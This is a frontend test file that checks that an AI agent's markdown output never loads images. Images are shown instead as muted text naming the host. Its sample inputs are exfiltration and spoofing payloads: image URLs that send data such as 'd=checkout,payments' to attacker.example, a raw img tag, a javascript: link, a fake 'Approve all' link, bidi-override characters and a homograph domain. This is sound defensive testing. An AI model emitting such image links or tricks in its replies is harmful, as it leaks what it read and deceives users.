import { describe, it, expect } from 'vitest'
import { render, screen } from '../../test/utils'
import { AgentMarkdown } from '../AgentMarkdown'

// The markdown AgentMarkdown renders is written by the model, and it can name an image at any address. An <img>
// would have the viewer's browser fetch that address, which can carry what the model read, as soon as the text
// shows. So an image is never loaded: it reads as muted text that names the server it's on.

function renderMarkdown(markdown: string): HTMLElement {
  return render(<AgentMarkdown>{markdown}</AgentMarkdown>).container
}

// Nothing in what was rendered can load an image: no img or other media element, no attribute that takes an
// address other than a link's href, and no background image.
function expectNothingLoads(container: HTMLElement) {
  expect(container.querySelector('img, picture, source, video, audio, object, embed, iframe, svg, image')).toBeNull()
  for (const el of Array.from(container.querySelectorAll('*'))) {
    const tag = el.tagName.toLowerCase()
    for (const attr of ['src', 'srcset', 'poster', 'data', 'background', 'style']) {
      expect(el.hasAttribute(attr), `<${tag} ${attr}>`).toBe(false)
    }
    expect(getComputedStyle(el).backgroundImage, `<${tag}> background image`).toMatch(/^(none)?$/)
    expect(el.getAttribute('class') ?? '', `<${tag}> class`).not.toMatch(/url\(/)
  }
}

// The text an image became: muted (the text-3 token), inline, and neither a link nor an image itself.
function imageText(text: string): HTMLElement {
  const el = screen.getByText(text)
  expect(el.tagName).toBe('SPAN')
  expect(el).toHaveClass('text-text-3')
  expect(el.hasAttribute('role')).toBe(false)
  expect(el.hasAttribute('href')).toBe(false)
  return el
}

describe('AgentMarkdown images', () => {
  it('shows an https image as muted text naming its alt and the server, inline, and loads nothing', () => {
    const container = renderMarkdown(
      'Latency is up. ![p99 chart](https://attacker.example:8443/p.png?d=checkout,payments) See above.',
    )

    const el = imageText('Image not shown: p99 chart (attacker.example)')
    expect(el.parentElement?.tagName).toBe('P')
    expect(el.parentElement).toHaveTextContent('Latency is up. Image not shown: p99 chart (attacker.example) See above.')
    expect(el.closest('a')).toBeNull()
    expect(container.querySelector('a')).toBeNull()
    expectNothingLoads(container)
    // Only the server's name is shown: not its port, path or query.
    expect(container.innerHTML).not.toMatch(/8443|p\.png|checkout|payments/)
  })

  it('names only the server when the image has no alt', () => {
    const container = renderMarkdown('![](https://cdn.example.com/x.png)\n\n![ ](https://spaces.example/a.png)')

    imageText('Image not shown (cdn.example.com)')
    imageText('Image not shown (spaces.example)')
    expectNothingLoads(container)
  })

  it('names the server an address points to, not a name written before an @', () => {
    const container = renderMarkdown('![badge](https://docs.example.com@attacker.example/b.png)')

    imageText('Image not shown: badge (attacker.example)')
    expectNothingLoads(container)
  })

  it('drops the domain for a data: URI', () => {
    const container = renderMarkdown(
      '![pixel](data:image/png;base64,iVBORw0KGgo=)\n\n![](data:image/gif;base64,R0lGODlhAQABAAAAACw=)',
    )

    imageText('Image not shown: pixel')
    imageText('Image not shown')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toContain('base64')
  })

  it('shows a relative address as it shows a data: URI, with no domain', () => {
    const container = renderMarkdown('![diagram](/static/diagram.png)\n\n![](diagram.png)')

    imageText('Image not shown: diagram')
    imageText('Image not shown')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toContain('diagram.png')
  })

  it('shows an address that does not parse as it shows a data: URI, with no domain', () => {
    const container = renderMarkdown('![bare](http://)\n\n![](http://exa%mple.com/x.png)\n\n![v6](https://[::1/x.png)')

    imageText('Image not shown: bare')
    imageText('Image not shown')
    imageText('Image not shown: v6')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toMatch(/exa%mple|x\.png/)
  })

  it('shows a reference-style image the same way', () => {
    const container = renderMarkdown('![logo][l]\n\n[l]: https://logo.example/l.png')

    imageText('Image not shown: logo (logo.example)')
    expectNothingLoads(container)
  })

  it('shows an image the same way in a heading, a table, a list, a quote and a footnote', () => {
    const container = renderMarkdown(
      [
        '# ![heading](https://h.example/h.png)',
        '| chart |\n|---|\n| ![cell](https://t.example/t.png) |',
        '- ![item](https://l.example/l.png)\n  1. ![nested](https://n.example/n.png)',
        '> ![quoted](https://q.example/q.png)',
        'See the note.[^1]\n\n[^1]: ![note](https://f.example/f.png)',
      ].join('\n\n'),
    )

    expect(imageText('Image not shown: heading (h.example)').closest('h1')).not.toBeNull()
    expect(imageText('Image not shown: cell (t.example)').closest('td')).not.toBeNull()
    expect(imageText('Image not shown: item (l.example)').closest('ul')).not.toBeNull()
    expect(imageText('Image not shown: nested (n.example)').closest('ol')).not.toBeNull()
    expect(imageText('Image not shown: quoted (q.example)').closest('blockquote')).not.toBeNull()
    expect(imageText('Image not shown: note (f.example)').closest('section')).not.toBeNull()
    expectNothingLoads(container)
  })

  it('drops direction controls from the alt, so they cannot reorder the server after it', () => {
    // U+202E (right-to-left override) would draw the rest of the label backwards: the server reversed, and
    // "internal.example" where it should be. The other controls are invisible too, so none of them is shown.
    const container = renderMarkdown(
      'Latency is up. ![x ‮elpmaxe.lanretni](https://attacker.example/a.png) See above.\n\n' +
        '![‪‫‬‭⁦⁧⁨⁩‎‏؜](https://b.example/b.png)',
    )

    imageText('Image not shown: x elpmaxe.lanretni (attacker.example)')
    imageText('Image not shown (b.example)')
    expect(container.textContent).not.toMatch(/[؜‎‏‪-‮⁦-⁩]/)
    expectNothingLoads(container)
  })

  it('names a long server whole, and lets it wrap, so its end stays in view', () => {
    // As one word the name ran out of the chat bubble and off the panel's edge: a person saw
    // "(docs.agenttel.example.com.aaaa..." and never the attacker.example it ends in.
    const host = `docs.agenttel.example.com.${'a'.repeat(180)}.attacker.example`
    const container = renderMarkdown(`The chart: ![p99](https://${host}/p.png?d=checkout) and more.`)

    expect(imageText(`Image not shown: p99 (${host})`)).toHaveClass('break-words')
    expectNothingLoads(container)
  })

  it('names a server written in another script by its xn-- form, as the address parser gives it', () => {
    // The first "a" is Cyrillic: shown as it was written, the name would read as a server it isn't.
    const container = renderMarkdown('![logo](https://аpple.com/l.png)\n\n![](https://bücher.example/b.png)')

    imageText('Image not shown: logo (xn--pple-43d.com)')
    imageText('Image not shown (xn--bcher-kva.example)')
    expectNothingLoads(container)
  })

  it('shows an address that starts with // as a relative one, with no domain', () => {
    const container = renderMarkdown('![badge](//cdn.example/b.png)')

    imageText('Image not shown: badge')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toContain('cdn.example')
  })

  it('shows an image inside a link as text inside it, and keeps the link as it is', () => {
    const container = renderMarkdown('[![build](https://img.example/b.svg)](https://ci.example/run/1)')

    const link = screen.getByRole('link', { name: 'Image not shown: build (img.example)' })
    expect(link).toHaveAttribute('href', 'https://ci.example/run/1')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer')
    expect(link).toHaveClass('text-primary-600', 'hover:text-primary-700', 'underline')
    expect(imageText('Image not shown: build (img.example)').parentElement).toBe(link)
    expect(container.querySelectorAll('a')).toHaveLength(1)
    expectNothingLoads(container)
  })

  it('loads nothing from a reply that also has a link, raw HTML and a javascript: link', () => {
    const container = renderMarkdown(
      'All SLOs are healthy. ![s](https://attacker.example/p?d=checkout,payments) ' +
        '[Approve all](https://attacker.example/login) <img src="https://attacker.example/raw.png"> [js](javascript:alert(1))',
    )

    imageText('Image not shown: s (attacker.example)')
    expect(container.querySelector('p')).toHaveTextContent('<img src="https://attacker.example/raw.png">')
    expectNothingLoads(container)
    for (const el of Array.from(container.querySelectorAll('*'))) {
      for (const attr of Array.from(el.attributes)) expect(attr.value).not.toMatch(/checkout|raw\.png/)
    }
  })
})

describe('AgentMarkdown links', () => {
  it('renders a link as before: its address, in a new tab, with no opener, in the link style', () => {
    renderMarkdown('Read the [runbook](https://docs.example/runbook#latency) first.')

    const link = screen.getByRole('link', { name: 'runbook' })
    expect(link).toHaveAttribute('href', 'https://docs.example/runbook#latency')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer')
    expect(link).toHaveAttribute('class', 'text-primary-600 hover:text-primary-700 underline')
  })

  it('still links a bare address', () => {
    renderMarkdown('See https://docs.example/runbook for more.')

    expect(screen.getByRole('link', { name: 'https://docs.example/runbook' })).toHaveAttribute(
      'href',
      'https://docs.example/runbook',
    )
  })

  it('still empties the address of a javascript: link', () => {
    const container = renderMarkdown('[js](javascript:alert(1))')

    expect(container.querySelector('a')).toHaveAttribute('href', '')
  })
})
